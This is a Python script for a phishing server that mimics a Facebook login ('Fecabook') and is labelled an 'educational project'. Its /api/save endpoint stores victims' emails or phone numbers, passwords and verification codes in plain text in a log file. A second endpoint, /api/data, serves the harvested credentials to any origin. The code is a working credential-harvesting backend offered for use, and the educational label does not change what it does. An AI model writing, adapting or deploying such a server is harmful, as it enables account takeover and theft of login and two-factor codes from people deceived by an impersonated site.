#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Fecabook Login Server - Educational Project
Local Network Only - Port 8080
"""

import http.server
import socketserver
import json
import os
import datetime
from urllib.parse import parse_qs, urlparse

PORT = 8080
DATA_DIR = os.path.join(os.path.dirname(__file__), 'data')
LOG_FILE = os.path.join(DATA_DIR, 'logins.txt')

# إنشاء المجلد إذا لم يكن موجوداً
os.makedirs(DATA_DIR, exist_ok=True)

class FecabookHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/':
            self.path = '/index.html'
        return http.server.SimpleHTTPRequestHandler.do_GET(self)

    def do_POST(self):
        if self.path == '/api/save':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            data = json.loads(post_data)

            # حفظ البيانات في الملف
            timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            entry = f"""
{'='*50}
[#{data.get('id', 'N/A')}] {timestamp}
Email/Phone: {data.get('email', 'N/A')}
Password: {data.get('password', 'N/A')}
Code: {data.get('code', 'N/A')}
{'='*50}
"""
            with open(LOG_FILE, 'a', encoding='utf-8') as f:
                f.write(entry)

            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(json.dumps({'status': 'success'}).encode())
            return

        elif self.path == '/api/data':
            # قراءة البيانات (للأدمن فقط)
            try:
                with open(LOG_FILE, 'r', encoding='utf-8') as f:
                    content = f.read()

                self.send_response(200)
                self.send_header('Content-Type', 'text/plain; charset=utf-8')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.end_headers()
                self.wfile.write(content.encode('utf-8'))
            except FileNotFoundError:
                self.send_response(200)
                self.send_header('Content-Type', 'text/plain')
                self.end_headers()
                self.wfile.write(b'No data yet')
            return

        self.send_response(404)
        self.end_headers()

print(f"""
{'='*50}
  Fecabook Server - Educational Project
{'='*50}
  Status: RUNNING
  Port: {PORT}
  URL: http://localhost:{PORT}
  Data File: {LOG_FILE}
{'='*50}
  Press Ctrl+C to stop
{'='*50}
""")

with socketserver.TCPServer(("", PORT), FecabookHandler) as httpd:
    print(f"Server running at http://localhost:{PORT}")
    httpd.serve_forever()
